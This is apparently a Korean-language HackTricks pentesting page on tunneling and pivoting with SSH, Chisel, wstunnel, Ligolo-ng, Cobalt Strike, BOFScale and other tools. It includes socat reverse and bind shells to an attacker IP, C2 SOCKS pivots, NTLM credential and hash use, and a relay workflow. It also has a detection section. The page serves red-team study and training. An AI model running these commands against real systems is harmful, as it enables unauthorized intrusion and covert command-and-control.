# <span class="translation-source-anchor" id="tunneling-and-port-forwarding"></span>터널링 및 포트 포워딩

{{#include ../banners/hacktricks-training.md}}

로컬 HTTP 또는 TCP 서비스를 공개 릴레이를 통해 게시하려면 [로컬 서비스를 인터넷에 노출하기](expose-local-to-the-internet.md)를 참조하세요. 이 장에서는 호스트 간 포워딩과 피벗을 다룹니다.

## <span class="translation-source-anchor" id="nmap-tip"></span>Nmap 팁

> [!WARNING]
> Nmap의 프록시 지원은 TCP 연결로 제한되며 핑, 포트 또는 OS 탐지 스캔에는 적용되지 않습니다. 스캐너가 SOCKS 프록시 뒤에 있다면 **호스트 검색을 비활성화** (`-Pn`)하고 **TCP 연결 스캔** (`-sT`)을 사용하세요.<sup>[[5]](#references)</sup>

## **Bash**

**호스트 -> 점프 호스트 -> 내부A -> 내부B**

마지막 명령은 Evil-WinRM의 `-u` 및 `-i` 옵션으로 계정과 WinRM 호스트를 지정합니다. 기본 WinRM 포트는 5985입니다.<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

OpenSSH는 암호화된 채널을 통해 X11 연결, 임의의 TCP 포트 및 Unix 도메인 소켓을 포워딩할 수 있습니다.<sup>[[6]](#references)</sup>

SSH 그래픽 연결(X)

`-Y`는 신뢰된 X11 포워딩을 활성화하고, `-C`는 포워딩되는 데이터의 압축을 요청합니다.<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### <span class="translation-source-anchor" id="remote-port2port"></span>원격 포트 간 연결

SSH 서버에 새 포트 열기 --> 다른 포트

원격(`-R`) 포워딩은 SSH 서버에서 수신 대기하고 로컬 측에 연결합니다. 명시적인 바인드 주소에 따라 해당 수신 포트에 연결할 수 있는 인터페이스가 결정됩니다.<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### <span class="translation-source-anchor" id="port2port"></span>포트 간 연결

로컬 포트 --> 침해된 호스트(SSH) --> Third_box:Port

로컬(`-L`) 포워딩은 클라이언트에서 수신 대기하고 SSH 서버 측에서 대상에 연결합니다.<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### <span class="translation-source-anchor" id="port2hostnet-proxychains"></span>포트에서 호스트 네트워크로(proxychains)

로컬 포트 --> 침해된 호스트(SSH) --> 어디든지

동적(`-D`) 포워딩은 연결이 원격 측에서 열리는 로컬 SOCKS4/SOCKS5 수신기를 생성합니다.<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### <span class="translation-source-anchor" id="multi-hop-with-proxyjump"></span>ProxyJump를 사용한 다중 홉

`-J`/`ProxyJump`는 쉼표로 구분된 하나 이상의 점프 호스트를 통해 대상에 연결합니다. 포워딩 옵션은 최종 SSH 연결에 적용되므로, 아래 SOCKS 수신기는 첫 번째 바스천이 아니라 `internal-target`에서 대상에 연결합니다. 점프 호스트에 로그인한 다음 그곳에서 두 번째 SSH 클라이언트를 시작하지 않아도 됩니다.<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

점프 머신별 옵션은 `~/.ssh/config`에 지정해야 합니다. 대상 호스트용으로 명령줄에 지정한 설정은 중간 호스트에 자동으로 적용되지 않습니다.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-port-forwarding"></span>역방향 포트 포워딩

DMZ를 거쳐 내부 호스트에서 사용자 호스트로 리버스 셸을 가져올 때 유용합니다:

서버의 `GatewayPorts` 설정은 원격 포워딩이 루프백 이외의 주소에 바인딩될 수 있는지 제어하며, 기본값은 `no`입니다.<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### <span class="translation-source-anchor" id="vpn-tunnel"></span>VPN 터널

이 root 기반 예시는 두 호스트 모두에 터널 장치를 만듭니다. 서버에서 tun 포워딩을 허용해야 하며, 선택한 계정에 tun 장치에 대한 접근 권한이 있어야 합니다. 여기서는 `PermitRootLogin yes` 설정을 사용해 `root` 계정으로 접속할 수 있습니다.<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

서버 측에서 포워딩 활성화

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

클라이언트 측에서 새 경로 설정

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **보안 – Terrapin 공격(CVE-2023-48795)**  
> OpenSSH 9.6에는 Terrapin의 초기 전송 무결성 공격에 대응하기 위해 strict-KEX 확장이 추가되었습니다. 가능한 경우 양쪽 피어를 모두 업데이트하고, 이전 구현에 대해서는 전달된 채널이 버전만으로 보호된다고 가정하지 말고 공급업체 지침을 따르세요.<sup>[[8]](#references)</sup>

## SSHUTTLE

호스트를 통해 서브네트워크로 향하는 모든 **트래픽**을 **터널링**하려면 **ssh**를 사용할 수 있습니다.**서브네트워크** \
예를 들어 10.10.10.0/24로 향하는 모든 트래픽을 포워딩하려면

`sshuttle`은 SSH를 통해 투명 프록시 기능을 제공하며, 아래와 같이 서브넷과 사용자 지정 SSH 명령을 선택할 수 있습니다.<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

개인 키로 연결

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

Metasploit의 `portfwd`는 로컬 및 원격 포워딩을 지원합니다. SOCKS 프록시 모듈은 세션 경로 또는 `autoroute`와 함께 사용하도록 설계되었으며, 아래 예시에서는 기본적으로 1080 포트에서 수신 대기합니다.<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### <span class="translation-source-anchor" id="port2port-1"></span>포트 간 연결

로컬 포트 --> 침해된 호스트(활성 세션) --> Third_box:Port

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

또 다른 방법:

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## <span class="translation-source-anchor" id="cobalt-strike"></span>코발트 스트라이크

Cobalt Strike의 Beacon은 Beacon을 통해 SOCKS4a/SOCKS5 연결을 릴레이할 수 있습니다. `rportfwd`는 침해된 호스트에서 바인딩하고, `rportfwd_local`은 Cobalt Strike 클라이언트에서 대상 연결을 시작합니다.<sup>[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="socks-proxy"></span>SOCKS 프록시

Beacon을 통해 트래픽을 라우팅해야 하는 인터페이스에서 Team Server의 포트를 엽니다.<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> 이 경우 **포트는 Team Server가 아닌 Beacon 호스트에서 열리고**, 트래픽은 Team Server로 전송된 다음, 거기서 지정된 호스트:포트로 전달됩니다.<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

역방향 포트 포워딩 매뉴얼에는 다음과 같은 동작이 설명되어 있습니다.<sup>[[14]](#references)</sup>

- Beacon의 역방향 포트 포워딩은 **개별 머신 간 중계가 아니라 Team Server로 트래픽을 터널링하도록** 설계되었습니다.
- P2P 링크를 포함해 트래픽은 **Beacon의 C2 트래픽 내에서 터널링됩니다**.
- 높은 포트 번호는 대개 권한이 필요한 포트의 제약을 피하지만, 대상 OS 정책과 기존 리스너는 여전히 영향을 미칩니다.

### <span class="translation-source-anchor" id="rport2port-local"></span>rPort2Port 로컬

> [!WARNING]
> 이 경우 **포트는 Team Server가 아닌 Beacon 호스트에서 열리고**, **트래픽은 Team Server가 아니라 Cobalt Strike 클라이언트로 전송된 다음** , 거기서 지정된 호스트:포트로 전달됩니다.<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## <span class="translation-source-anchor" id="yggdrasil-userspace-overlay-with-yggstack"></span>yggstack을 사용하는 Yggdrasil 사용자 공간 오버레이

[Yggstack](https://github.com/yggdrasil-network/yggstack)은 TUN 인터페이스나 관리자 권한 없이 Yggdrasil의 암호화된 IPv6 메시 네트워크에 접속합니다. 오버레이로 들어오는 연결을 위한 로컬 SOCKS5 리스너와 양방향 TCP 포워딩을 제공합니다.<sup>[[64]](#references)</sup> 피벗은 설정된 피어에 연결할 수 있어야 하며, 오버레이 주소에 연결하려면 운영자 엔드포인트도 메시 네트워크에 접속해야 합니다.<sup>[[65]](#references)</sup>

구성을 생성하고 연결 가능한 피어 URI를 `Peers` 섹션에 추가한 다음, SOCKS 리스너 또는 원격 포트 노출 모드를 선택합니다.<sup>[[64]](#references)[[65]](#references)</sup> 후자를 사용하면 `127.0.0.1:8080`에 바인딩된 서비스를 일반 인터넷이 아닌 노드의 Yggdrasil 주소에서 포트 `18080`로 노출합니다. 공용 메시 네트워크에서는 다른 오버레이 노드가 노출된 서비스에 연결할 수 있으므로, 피어 연결은 접근 제어 경계가 아닙니다.<sup>[[64]](#references)[[66]](#references)</sup> 아래 명령은 동일한 노드를 실행하는 두 가지 대안입니다.<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

Go 에이전트는 별도의 `yggstack` 프로세스를 실행하는 대신 사용자 공간 스택을 포함할 수 있습니다. ESET은 매번 시작할 때 새 Ed25519 ID를 생성해 오버레이 IPv6 주소를 변경하고, 공개되는 노드 메타데이터를 제한하기 위해 `NodeInfo`를 비우고 `NodeInfoPrivacy`를 설정하는 구현을 문서화했습니다. 이 구현은 메시 네트워크 내부의 HTTPS 엔드포인트와 통신하고 오버레이 주소를 통해 로컬 TCP 리스너를 노출할 수 있었습니다.<sup>[[64]](#references)[[67]](#references)</sup>

오버레이는 일반적인 외부 송신 트래픽 관점에서 최종 목적지를 숨길 수 있지만, 피어 연결이나 직접 피어에게 보이는 소스 IP까지 숨기지는 못합니다. Yggdrasil은 익명성을 제공하지 않습니다.<sup>[[66]](#references)[[67]](#references)</sup> 암호화된 전송과 익명성의 차이는 [네트워크 프라이버시 및 익명 연결](../privacy/network-privacy-and-anonymous-connectivity.md)을 참조하세요.

## <span class="translation-source-anchor" id="tailcat-accountless-userspace-tcp-forwarding"></span>Tailcat: 계정 없는 사용자 공간 TCP 포워딩

Tailcat은 Tailscale의 제어 플레인 없이 WireGuard/NAT 트래버설/DERP 데이터 플레인을 사용합니다. Tailscale 계정이나 관리자 권한이 필요하지 않으며, 호스트 경로를 설치하거나 DNS를 변경하지도 않습니다. [Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve)이나 프로세스 내 [BOFScale tailnet](#bofscale---cdn-fronted-in-process-tailnet)과 달리, 서버는 *tailcat 주소*를 대역 외 방식으로 공유합니다. 클라이언트는 이 주소를 사용해 원격 노드에서 서비스되는 포트에 연결합니다.<sup>[[62]](#references)</sup>

원격 노드의 포트 `4444`에서 이미 수신 대기 중인 TCP 서비스의 경우, 해당 노드에서 `serve`를 시작하고 출력된 주소를 클라이언트의 `forward`에 전달합니다. 두 번째 명령은 기본적으로 `127.0.0.1:18080`에 바인딩되므로, 일반 TCP 소켓만 지원하는 로컬 프로세스는 이 루프백 포트에 연결할 수 있고 Tailcat은 해당 트래픽을 원격 포트 `4444`로 전달합니다.<sup>[[62]](#references)</sup> 포트 번호는 Tailcat에만 한정된 것이 아닙니다.<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

주소에는 서버의 WireGuard 공개 키와 현재 릴리스의 기본 설정에 따라 사전 공유 키가 포함됩니다. 이 주소는 자격 증명처럼 취급하세요. 제한이 없는 서버는 주소를 아는 피어의 연결을 허용합니다. 임시 주소는 서버가 종료되면 더 이상 작동하지 않습니다. 저장된 `default` 키가 있으면 일반 `serve` 명령은 이후 실행에서도 안정적인 주소를 재사용하므로, 시작 메시지를 확인하고 주소가 노출될 수 있다면 `serve --allow`로 클라이언트를 제한하세요.<sup>[[62]](#references)</sup>

연결은 직접 UDP 경로나 DERP 릴레이를 사용할 수 있습니다. 따라서 전용 C2 도메인이 필요하지 않지만 네트워크 활동이 사라지는 것은 아닙니다.<sup>[[62]](#references)[[63]](#references)</sup>

## <span class="translation-source-anchor" id="bofscale---cdn-fronted-in-process-tailnet"></span>BOFScale - CDN을 경유하는 프로세스 내 tailnet

[BOFScale](https://github.com/NetSPI/BOFscale)은 TUN 드라이버나 서비스를 설치하지 않고 수정된 Tailscale 오버레이를 Windows C2 임플란트 내부에서 실행합니다. 구성 요소는 비동기식 CGo `c-shared` `tailscaled` BOF-PE, 로컬 API와 통신하는 소형 C++ BOF-PE, 비동기식 `socksportfwd` TCP-to-SOCKS5 브리지의 세 가지입니다.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="cdn-compatible-ts2021-and-derp"></span>CDN 호환 TS2021 및 DERP

Tailscale은 일반적으로 Noise 기반 TS2021 제어 채널과 DERP 릴레이에 독점적인 HTTP 업그레이드를 사용합니다. BOFScale은 이 바이트 스트림을 유지하면서 RFC 6455 WebSocket으로 전달하고, `Sec-WebSocket-Protocol: ts2021` 또는 `derp`를 사용합니다. 따라서 운영자가 제어하는 Headscale/DERP 오리진을 표준 WebSocket 업그레이드만 허용하는 CDN 뒤에 둘 수 있습니다. 패치된 클라이언트는 HTTP `500` 응답 후 WebSocket을 통한 TS2021 재시도를 수행하고, HTTP `426` 응답 후 DERP를 재시도하며, DERP WebSocket 다이얼러가 호스트 프록시 설정을 따르도록 합니다. BOF는 실패가 예상되는 첫 시도를 건너뛰기 위해 `TS_DEBUG_DERP_WS_CLIENT=1`을 설정합니다.<sup>[[53]](#references)[[54]](#references)</sup>

CDN과 오리진 프록시는 `/ts2021` 및 `/derp`에 대한 WebSocket 업그레이드를 보존하고, `/key`는 일반 HTTP로 전달해야 합니다. 또한 릴레이 세션은 무기한 열려 있을 수 있으므로 내부 읽기/쓰기 시간 제한을 비활성화해야 합니다. 제공된 Headscale 구성은 `verify_clients`를 활성화하고 운영자에 내장된 DERP 맵만 게시하며, Tailscale이 운영하는 릴레이로 대체 연결되는 것을 막기 위해 `derp.urls`를 비워 둡니다.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="in-process-daemon-and-named-pipe-control"></span>프로세스 내 데몬 및 명명된 파이프 제어

별도로 지정하지 않으면 BOF 진입점은 `tailscaled`를 `-tun=userspace-networking`, `-state mem:`, `-no-logs-no-support` 옵션으로 시작한 다음 UUID 이름의 파이프를 생성합니다. Go stdout/stderr를 OS 파이프를 통해 Beacon 출력 API로 리디렉션하므로, 데몬과 Go 런타임 전체는 상주하지만 상태와 로그는 Tailscale 디렉터리에 기록되지 않습니다.<sup>[[53]](#references)[[54]](#references)</sup>

경량 클라이언트는 해당 파이프를 통해 Tailscale의 HTTP/1.0 로컬 API를 재현합니다. 데몬의 `safesocket` 계층이 파이프 클라이언트를 가장하고 `Tailscale-Cap: 125`를 전송하며 로컬 API를 `up`, `down`, `status`에 매핑하기 때문에 `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION`로 파이프를 연다, 경로 광고 및 종료 작업.<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> 데몬에 종료를 요청한 뒤 수동으로 매핑한 Go BOF-PE를 언로드하지 마세요. 런타임 및 가비지 컬렉터 고루틴이 로더가 매핑 해제한 메모리에서 계속 실행될 수 있습니다. `tailscaled`를 임시 프로세스에서 실행하고, 최종 정리를 위해 해당 프로세스를 종료하세요.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="bridge-host-originated-traffic-through-userspace-socks5"></span>사용자 공간 SOCKS5를 통해 호스트에서 시작된 트래픽 브리지

인바운드 tailnet 연결과 광고된 서브넷 경로는 사용자 공간 네트워크 스택 내에서 작동하지만, 침해된 호스트의 일반 프로세스에는 오버레이로 향하는 OS 경로가 없습니다. 따라서 `socksportfwd`는 피해자 측 TCP 포트에서 수신 대기하고, 데몬의 `0.0.0.0:1080` 리스너와 SOCKS5 `NO AUTH` 협상을 수행한 다음 tailnet 대상에 `CONNECT`를 요청하고 양방향으로 비동기 중계합니다. 대상이 MagicDNS 이름이면 `ATYP_DOMAIN`을 사용해 `tailscaled`가 Windows 확인자에 이름을 노출하지 않고 이름을 확인하도록 합니다.<sup>[[53]](#references)[[54]](#references)</sup>

아래에는 최소한의 운영자 작업 흐름이 나와 있습니다. 기본 Tailscale은 이 CDN 설계를 통해 연결할 수 없으므로 운영자 노드와 임플란트 모두 패치된 바이너리를 사용해야 합니다.<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

로컬 포워딩을 사용하면 겉으로 보이는 인증 리스너와 릴레이 도구를 분리할 수 있습니다. 시스템이 침해된 호스트의 바인딩된 포트에 인증하도록 유도하고, tailnet을 통해 `ntlmrelayx`로 전달한 뒤 AD CS, LDAP, HTTP, SMB 또는 기타 호환 대상에 다시 릴레이합니다. 취약점별 단계를 보려면 [WebDAV NTLM 강제 인증](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie)과 [ESC8 AD CS 릴레이](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)를 참조하세요. BOFScale은 전송 수단일 뿐입니다.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>탐지

단일한 약한 지표가 아니라 다음 지표의 조합을 찾아보세요. 일반적으로 Go 기반이 아닌 프로세스에서 실행되는 Go 런타임, 허용 범위가 넓은 SDDL `D:(A;;GA;;;WD)`을 사용하는 UUID 파이프, 예상치 못한 `0.0.0.0:1080` SOCKS 리스너, CDN 주소로 연결되는 장시간 TLS WebSocket입니다. TLS 검사 기능을 사용한다면, 소유 프로세스가 승인된 `tailscaled` 서비스가 아닌 경우 `Sec-WebSocket-Protocol: derp` 또는 `ts2021`을 탐지 대상으로 지정하세요. 저장소의 `bofscale.yar` 규칙은 세 가지 BOF-PE 구성 요소 모두에 대한 메모리 시그니처를 제공합니다.<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

프로젝트는 `tunnel.aspx`, `tunnel.ashx`, `tunnel.jsp`, `tunnel.php` 등의 웹 터널 엔드포인트를 제공합니다. 로컬 프록시를 시작하기 전에 지원되는 엔드포인트 하나를 업로드하세요.<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

[https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)\
릴리스 페이지에서 다운로드할 수 있습니다. Chisel은 SSH로 보호되는 연결을 사용해 HTTP로 TCP/UDP 트래픽을 전송합니다. 호환되는 클라이언트 및 서버 빌드를 사용하고, 선택한 릴리스의 명령 구문을 확인하세요.<sup>[[16]](#references)</sup>

### SOCKS

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### <span class="translation-source-anchor" id="port-forwarding"></span>포트 포워딩

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

[`wstunnel`](https://github.com/erebe/wstunnel)은 WebSocket, HTTP/2 또는 WebTransport(QUIC 기반 HTTP/3)를 통해 정적 또는 동적 포워딩을 수행합니다. 현재 빌드는 TCP, UDP, Unix 소켓, stdio, SOCKS5, HTTP 프록시, Linux 투명 프록시 리스너를 포워드 및 리버스 모드 모두에서 지원합니다.<sup>[[52]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-socks5-pivot"></span>리버스 SOCKS5 피벗

공격자 측에서 서버를 실행하고, `-R`을 사용해 피벗이 아웃바운드로 연결되도록 합니다. 이 방향에서는 SOCKS5 리스너가 **서버**에 생성되고, 요청된 연결은 **클라이언트/피벗** 네트워크에서 시작됩니다.<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

리버스 정적 포워딩도 같은 방향으로 작동합니다. 예를 들어, 다음은 피벗이 접근할 수 있는 `10.10.10.20:445`를 공격자 루프백 포트 `8445`에 노출합니다:<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

### <span class="translation-source-anchor" id="egress-and-transport-details"></span>이그레스 및 전송 세부 정보

- 명시적 HTTP 프록시를 통과하려면 클라이언트에 `-p http://user:pass@proxy:8080`를 추가합니다. `curl` 같은 클라이언트에서 `socks5h://127.0.0.1:1080`를 사용하거나 애플리케이션에서 프록시 DNS를 활성화하면, 내부 이름이 로컬 리졸버로 유출되지 않고 터널 너머에서 해석됩니다.<sup>[[52]](#references)</sup>
- `wss://`는 TLS로 보호되는 WebSocket을 선택합니다. `https://` 클라이언트는 HTTP/2를 선택하지만, 리버스 프록시/CDN의 버퍼링이나 HTTP/1 변환은 양방향 스트림을 흔히 손상시키므로 이 모드를 테스트할 때는 wstunnel 서버를 직접 노출하세요.<sup>[[52]](#references)</sup>
- `wts://`는 QUIC을 통한 WebTransport를 선택합니다. `--enable-webtransport` 또는 `wts://` 리슨 URL을 사용해 서버를 시작하고, 리스닝 포트에서 UDP를 허용하세요. 이 모드는 일반적인 HTTP `CONNECT` 프록시를 통과할 수 없습니다. 해당 프록시는 TCP를 전달하기 때문입니다.<sup>[[52]](#references)</sup>

> [!WARNING]
> 업스트림 프로젝트는 내장된 자체 서명 인증서를 개인정보 보호 수단으로 간주하지 말라고 경고합니다. 유효한 사용자 지정 인증서와 `--tls-verify-certificate`(또는 mTLS)를 사용하고, 원격 접근이 의도된 경우가 아니라면 프록시 리스너를 루프백에 바인딩하세요. 기밀성이 중요한 경우에는 이미 보안이 적용된 프로토콜을 터널링하세요.<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

Ligolo-ng 빠른 시작 가이드에는 프록시의 TUN 인터페이스, 에이전트의 인증서 지문 검증, 터널링된 네트워크의 경로 설정이 설명되어 있습니다.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="tunneling"></span>터널링

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### <span class="translation-source-anchor" id="agent-binding-and-listening"></span>에이전트 바인딩 및 리스닝

Ligolo-ng는 에이전트에 리스너를 추가해 프록시 측 주소로 포워딩할 수 있으며, 예약된 `240.0.0.0/4` 범위를 라우팅하면 에이전트 로컬 서비스에 접근할 수 있습니다.<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### <span class="translation-source-anchor" id="access-agents-local-ports"></span>에이전트의 로컬 포트에 접근

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

Rpivot은 피해자 측에서 리버스 터널을 시작하고 공격자의 루프백 주소에 SOCKS4 프록시를 노출합니다. README에는 NTLM 프록시 자격 증명 및 해시 옵션도 설명되어 있습니다.<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

**NTLM 프록시**를 통한 피벗

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

Socat은 `TCP-LISTEN`, `EXEC`, `SOCKS4A`, `OPENSSL`, `PROXY`와 같은 주소 유형을 조합합니다. 아래 예시에서는 문서화된 엔드포인트를 조합해 사용합니다.<sup>[[21]](#references)</sup>

### <span class="translation-source-anchor" id="bind-shell"></span>바인드 셸

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### <span class="translation-source-anchor" id="reverse-shell"></span>리버스 셸

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### <span class="translation-source-anchor" id="port2port-2"></span>포트 간 연결

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### <span class="translation-source-anchor" id="port2port-through-socks"></span>Socks를 통한 포트 간 연결

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

